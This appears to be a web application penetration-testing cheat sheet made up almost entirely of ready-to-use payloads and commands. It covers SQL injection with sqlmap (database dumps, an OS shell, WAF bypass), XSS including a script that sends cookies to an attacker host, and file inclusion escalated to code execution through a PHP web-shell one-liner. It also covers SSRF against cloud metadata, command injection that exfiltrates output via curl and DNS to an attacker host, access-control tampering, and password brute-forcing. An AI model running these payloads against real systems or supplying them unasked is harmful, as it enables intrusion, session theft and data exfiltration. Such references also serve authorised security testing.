# Web Application Testing

## SQL Injection

```bash
# Detection
' OR '1'='1
' OR '1'='1' --
" OR "1"="1
1; SELECT SLEEP(5)--

# SQLMap — basic
sqlmap -u "http://<target>/page?id=1" --dbs

# SQLMap — POST
sqlmap -u "http://<target>/login" --data="user=admin&pass=test" --dbs

# SQLMap — cookie-based
sqlmap -u "http://<target>/page" --cookie="session=abc123" --dbs

# SQLMap — dump table
sqlmap -u "http://<target>/page?id=1" -D <db> -T <table> --dump

# SQLMap — OS shell
sqlmap -u "http://<target>/page?id=1" --os-shell

# Bypass WAF
sqlmap -u "http://<target>/page?id=1" --tamper=space2comment,charunicodeescape
```

---

## Cross-Site Scripting (XSS)

```javascript
// Basic payloads
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><script>alert(1)</script>

// Cookie stealing
<script>document.location='http://<attacker>/steal?c='+document.cookie</script>

// Filter bypass
<ScRiPt>alert(1)</ScRiPt>
<script>alert`1`</script>
<img src="x" onerror="&#97;&#108;&#101;&#114;&#116;(1)">

// DOM-based
#<img src=x onerror=alert(1)>
javascript:alert(1)
```

---

## File Inclusion

```bash
# Local File Inclusion (LFI)
?page=../../../../etc/passwd
?page=....//....//....//etc/passwd
?page=php://filter/convert.base64-encode/resource=index.php

# LFI to RCE via log poisoning
# 1. Inject PHP in User-Agent:
curl -A "<?php system(\$_GET['cmd']); ?>" http://<target>
# 2. Include log file:
?page=/var/log/apache2/access.log&cmd=id

# LFI to RCE via /proc/self/environ
?page=/proc/self/environ&cmd=id

# Remote File Inclusion (RFI)
?page=http://<attacker>/shell.php

# PHP wrappers
?page=expect://id
?page=data://text/plain,<?php system($_GET['cmd']);?>
```

---

## SSRF

```bash
# Basic internal probe
url=http://127.0.0.1:80
url=http://localhost:22
url=http://169.254.169.254/latest/meta-data/   # AWS metadata

# Bypass filters
url=http://0x7f000001           # 127.0.0.1 in hex
url=http://2130706433           # 127.0.0.1 in decimal
url=http://127.1
url=http://[::1]                # IPv6 loopback

# SSRF to RCE via Gopher
url=gopher://127.0.0.1:6379/_FLUSHALL%0d%0a...
```

---

## Command Injection

```bash
# Basic payloads
; id
| id
`id`
$(id)
& id &

# Blind command injection (time-based)
; sleep 5
| ping -c 5 127.0.0.1

# Blind — out-of-band
; nslookup `whoami`.<attacker>.com
; curl http://<attacker>/?c=`id`
```

---

## IDOR & Access Control

```bash
# Test horizontal privilege escalation
GET /api/users/1001/profile
# Change to another user's ID
GET /api/users/1002/profile

# Test vertical privilege escalation
# Change role in request:
{"role": "admin"}

# Mass assignment
# Add unexpected params to POST body:
{"username": "user", "password": "pass", "role": "admin", "isAdmin": true}
```

---

## Useful Tools

```bash
# Burp Suite — intercept and modify requests
# Always run through Burp proxy: 127.0.0.1:8080

# Nikto — web server scanner
nikto -h http://<target>

# WhatWeb — fingerprint technologies
whatweb http://<target>

# Wfuzz — fuzzer
wfuzz -c -z file,/usr/share/wordlists/rockyou.txt -d "user=admin&pass=FUZZ" http://<target>/login
```
